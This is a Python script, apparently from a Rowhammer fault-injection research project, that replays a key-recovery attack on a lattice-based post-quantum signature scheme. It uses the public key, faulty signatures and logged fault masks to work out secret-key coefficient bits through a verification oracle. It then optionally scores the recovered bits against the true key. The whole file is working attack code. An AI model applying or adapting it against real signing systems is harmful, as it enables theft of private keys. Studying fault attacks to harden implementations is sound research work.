#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""全历史 S1FLIP 无真值盲回放。

攻击阶段只读取公钥、故障签名和 CSV 中的 (off, mask, shift)。
受损系数由 mask_to_coeffs() 推算；master 私钥不参与定位、候选生成或校正。
攻击结果先写入 --out，随后才可选读取 --sk 做聚合比特的真值评分。
"""
import argparse
import csv
import json
import time
from pathlib import Path

from sigcorrect_s1_mb import (
    N,
    correct_multibit,
    dv_options,
    mask_to_coeffs,
    sk_s1_coeffs,
)

MSG = b"Rowhammer-PQC fault injection demo message"
VALID_STORED = set(range(5))


def coeff_fully_determined(known_bits):
    cand = [st for st in VALID_STORED
            if all((st >> bit) & 1 == value for bit, value in known_bits.items())]
    return 2 - cand[0] if len(cand) == 1 else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--csv", required=True)
    ap.add_argument("--dir", required=True)
    ap.add_argument("--pk", required=True)
    ap.add_argument("--sk", help="仅在攻击结果写盘后读取，用于真值评分")
    ap.add_argument("--out", required=True)
    ap.add_argument("--limit", type=int, default=0, help="仅处理前 N 条 S1FLIP；0 为全部")
    args = ap.parse_args()

    pk = Path(args.pk).read_bytes()
    fdir = Path(args.dir)
    rows = [r for r in csv.reader(open(args.csv, newline=""))
            if r and r[0] == "S1FLIP"]
    if args.limit:
        rows = rows[:args.limit]

    known = {}
    per_batch = []
    n_hit = n_miss = n_aval = n_conflict = 0
    total_bits = 0
    total_tries = 0
    t_start = time.time()

    for ln, r in enumerate(rows, 1):
        ts, t, s, off, mask = r[1], int(r[2]), int(r[3]), int(r[4]), int(r[5], 16)
        shift = int(r[8]) if len(r) > 8 else 0
        tag = f"r{t}_s{s}_{ts}"
        sigf = fdir / f"s1sig_{tag}_0.bin"
        if not sigf.exists():
            raise FileNotFoundError(f"缺少故障签名: {sigf}")

        # 盲攻击输入：只由实验日志推算，不读取故障钥或 master 私钥。
        aff = mask_to_coeffs(off, mask, shift)
        combos = 1
        for flip3 in aff.values():
            combos *= len(dv_options(flip3))
        if not aff or combos > 200000:
            n_aval += 1
            per_batch.append({"line": ln, "tag": tag, "status": "avalanche",
                              "coeffs": sorted(aff), "combos": combos})
            print(f"[{ln:4d}] {tag}: AVALANCHE combos={combos}", flush=True)
            continue

        sig = sigf.read_bytes()
        hits, n_try, dt = correct_multibit(
            pk, MSG, sig, off, mask, shift, aff=None)
        total_tries += n_try
        if not hits:
            n_miss += 1
            per_batch.append({"line": ln, "tag": tag, "status": "miss",
                              "coeffs": sorted(aff), "combos": combos,
                              "tries": n_try, "seconds": dt})
            print(f"[{ln:4d}] {tag}: MISS coeffs={sorted(aff)}", flush=True)
            continue

        # 验签是通过公开公钥完成的预言机；多命中时保留全部数量并取首个恢复结果。
        idxs, bits_l, dvs = hits[0]
        staged = {}
        rec = {"line": ln, "tag": tag, "status": "hit", "n_hits": len(hits),
               "tries": n_try, "seconds": dt, "coeffs": []}
        for i, bits, dv in zip(idxs, bits_l, dvs):
            flip3 = aff[i]
            bpos = [b for b in range(3) if (flip3 >> b) & 1]
            staged[i] = dict(zip(bpos, bits))
            rec["coeffs"].append({"coeff": i, "bits": dict(zip(map(str, bpos), bits)),
                                  "dv": dv})

        conflicts = []
        for i, bitvals in staged.items():
            for b, v in bitvals.items():
                if b in known.get(i, {}) and known[i][b] != v:
                    conflicts.append([i, b, known[i][b], v])
        if conflicts:
            # 冲突批次不并入全局状态，避免后写值覆盖先验证据。
            n_conflict += 1
            rec["status"] = "conflict"
            rec["conflict"] = conflicts
            per_batch.append(rec)
            print(f"[{ln:4d}] {tag}: CONFLICT {conflicts}", flush=True)
            continue

        nb = 0
        for i, bitvals in staged.items():
            kb = known.setdefault(i, {})
            kb.update(bitvals)
            nb += len(bitvals)
        total_bits += nb
        n_hit += 1
        per_batch.append(rec)
        print(f"[{ln:4d}] {tag}: HIT coeffs={list(staged)} +{nb}bits", flush=True)

    full = {}
    for i, kb in known.items():
        value = coeff_fully_determined(kb)
        if value is not None:
            full[i] = value

    result = {
        "mode": "blind_no_master_in_attack",
        "attack_inputs": ["public_key", "faulty_signatures", "csv_off_mask_shift"],
        "rows": len(rows), "hit": n_hit, "miss": n_miss,
        "avalanche": n_aval, "conflict": n_conflict,
        "total_bit_events": total_bits, "total_tries": total_tries,
        "unique_coeffs": len(known),
        "known_bits": sum(len(kb) for kb in known.values()),
        "fully_recovered": {str(k): v for k, v in sorted(full.items())},
        "elapsed_seconds_attack": time.time() - t_start,
        "batches": per_batch,
    }
    out = Path(args.out)
    out.write_text(json.dumps(result, indent=1), encoding="utf-8")
    print("\n===== 盲攻击汇总（此时尚未读取 master） =====", flush=True)
    print(f"批次: hit={n_hit} miss={n_miss} avalanche={n_aval} "
          f"conflict={n_conflict} / {len(rows)}", flush=True)
    print(f"恢复比特事件: {total_bits}  唯一系数: {len(known)}  "
          f"已知比特: {result['known_bits']}  完全确定: {len(full)}", flush=True)
    print(f"攻击结果已写入 {out}", flush=True)

    if args.sk:
        # 真值只在盲攻击结果写盘后读取；不反哺攻击状态。
        skc = sk_s1_coeffs(Path(args.sk).read_bytes())
        mismatches = []
        checked = 0
        for i, kb in known.items():
            truth_stored = 2 - skc[i // N][i % N]
            for b, v in kb.items():
                checked += 1
                truth_bit = (truth_stored >> b) & 1
                if truth_bit != v:
                    mismatches.append({"coeff": i, "bit": b,
                                       "recovered": v, "truth": truth_bit})
        result["truth_evaluation"] = {
            "master_read_after_attack_output": True,
            "checked_unique_bits": checked,
            "mismatch_count": len(mismatches),
            "mismatches": mismatches,
        }
        out.write_text(json.dumps(result, indent=1), encoding="utf-8")
        print(f"真值评分: {checked} 个唯一比特，不符 {len(mismatches)}；结果已更新 {out}",
              flush=True)


if __name__ == "__main__":
    main()
